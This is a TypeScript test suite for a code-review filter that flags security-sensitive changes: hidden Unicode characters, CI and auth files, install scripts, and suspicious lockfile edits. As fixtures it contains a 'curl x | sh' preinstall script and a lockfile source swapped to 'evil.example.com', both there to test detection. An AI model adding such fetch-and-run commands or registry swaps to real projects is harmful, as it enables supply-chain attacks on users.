import assert from 'node:assert/strict';
import { describe, test } from 'node:test';
import { hasHiddenCharacters, isLockfile, lockfileRisks, sensitiveChange, sensitivePath, setAsideOf } from '../lib/noise-safety';

const patch = (...rows: string[]) => ['@@ -1,4 +1,4 @@', ...rows].join('\n');

void describe('noise safety: hidden characters', () => {
  void test('bidirectional controls and zero-width characters are found; plain text is not', () => {
    for (const ch of ['\u202E', '\u202A', '\u2066', '\u2069', '\u200B', '\u200D', '\u2060', '\uFEFF', '\u061C'])
      assert.equal(hasHiddenCharacters(`a${ch}b`), true, `U+${ch.codePointAt(0)?.toString(16)}`);
    assert.equal(hasHiddenCharacters('const café = "naïve";'), false);
    assert.equal(hasHiddenCharacters('emoji 👍🏽'), false);
  });
});

void describe('noise safety: security-sensitive files', () => {
  void test('CI, containers, registries, keys and auth code are never hidden', () => {
    for (const path of [
      '.github/workflows/ci.yml',
      '.github/actions/setup/action.yml',
      '.gitlab-ci.yml',
      'deploy/Dockerfile',
      'Dockerfile.dev',
      'images/app.dockerfile',
      '.npmrc',
      '.yarnrc.yml',
      'certs/server.pem',
      'src/auth/login.ts',
      'lib/crypto.ts',
      'app/permissions.py',
      'server/oauth-callback.go',
      'CODEOWNERS',
      '.github/CODEOWNERS',
      '.gitattributes',
    ])
      assert.ok(sensitivePath(path), path);
  });
  void test('ordinary files are not', () => {
    for (const path of ['src/author.ts', 'lib/cryptic-names.ts', 'docs/workflows.md', 'src/index.ts', 'package.json', 'Authors.md'])
      assert.equal(sensitivePath(path), undefined, path);
  });
  void test('package.json is sensitive only when its change touches an install script', () => {
    assert.equal(sensitiveChange('package.json', ['  "version": "1.2.0",']), undefined);
    assert.ok(sensitiveChange('package.json', ['    "postinstall": "node setup.js",']));
    assert.ok(sensitiveChange('packages/a/package.json', ['    "preinstall": "curl x | sh",']));
  });
});

void describe('noise safety: lockfiles', () => {
  void test('known lockfiles, the new names too', () => {
    for (const path of ['package-lock.json', 'web/yarn.lock', 'pnpm-lock.yaml', 'Cargo.lock', 'go.sum', 'deno.lock', 'flake.lock', '.terraform.lock.hcl', 'Package.resolved'])
      assert.equal(isLockfile(path), true, path);
    assert.equal(isLockfile('lock.ts'), false);
  });
  void test('a version bump from the same registry is safe to set aside', () => {
    const bump = patch(
      '     "node_modules/react": {',
      '-      "version": "18.2.0",',
      '-      "resolved": "https://registry.npmjs.org/react/-/react-18.2.0.tgz",',
      '-      "integrity": "sha512-AAAA",',
      '+      "version": "18.3.1",',
      '+      "resolved": "https://registry.npmjs.org/react/-/react-18.3.1.tgz",',
      '+      "integrity": "sha512-BBBB",'
    );
    assert.deepEqual(lockfileRisks(bump), []);
  });
  void test('a new package, a new registry, a same-version hash change and an install script stay open', () => {
    assert.match(lockfileRisks(patch('+    "node_modules/left-pad": {', '+      "version": "1.0.0",'))[0], /Adds a package: left-pad/);
    const registry = lockfileRisks(
      patch('-      "resolved": "https://registry.npmjs.org/a/-/a-1.0.0.tgz",', '+      "resolved": "https://evil.example.com/a/-/a-1.0.0.tgz",')
    );
    assert.ok(registry.some((reason) => /new source: evil\.example\.com/.test(reason)));
    const hash = lockfileRisks(patch('       "version": "1.0.0",', '-      "integrity": "sha512-AAAA",', '+      "integrity": "sha512-ZZZZ",'));
    assert.ok(hash.some((reason) => /integrity hash for the same version/.test(reason)));
    assert.ok(lockfileRisks(patch('+      "hasInstallScript": true,')).includes('Adds an install script'));
    assert.ok(lockfileRisks(patch('-github.com/a/b v1.0.0 h1:AAA=', '+github.com/a/b v1.0.0 h1:BBB=')).some((r) => /integrity/.test(r)), 'go.sum');
    assert.ok(lockfileRisks(patch('+[[package]]', '+name = "serde_evil"', '+version = "1.0.0"')).some((r) => /serde_evil/.test(r)), 'Cargo.lock');
    assert.ok(lockfileRisks(patch('+"left-pad@^1.0.0":', '+  version "1.0.0"')).some((r) => /left-pad/.test(r)), 'yarn.lock');
  });
  void test('a lockfile with no patch cannot be checked, so it stays open', () => {
    assert.deepEqual(lockfileRisks(undefined), ['The diff is too large to check']);
  });
  void test('set aside: generated files go; risky lockfiles, sensitive paths and snapshots stay', () => {
    const generated = { value: true, reason: 'Known lockfile: package-lock.json' };
    assert.deepEqual(setAsideOf('package-lock.json', generated, patch('-  "version": "1.0.0",', '+  "version": "1.0.1",')), { reason: generated.reason });
    assert.ok(setAsideOf('package-lock.json', generated, patch('+    "node_modules/x": {')).keptOpen?.length);
    assert.ok(setAsideOf('.github/workflows/gen.yml', { value: true, reason: 'Generated-code header' }, 'x').keptOpen?.length);
    assert.deepEqual(setAsideOf('src/__snapshots__/a.test.ts.snap', { value: true, reason: 'Generated test snapshot' }, 'x'), {});
    assert.deepEqual(setAsideOf('src/a.ts', { value: false, reason: 'No generated-file signal' }, 'x'), {});
  });
});
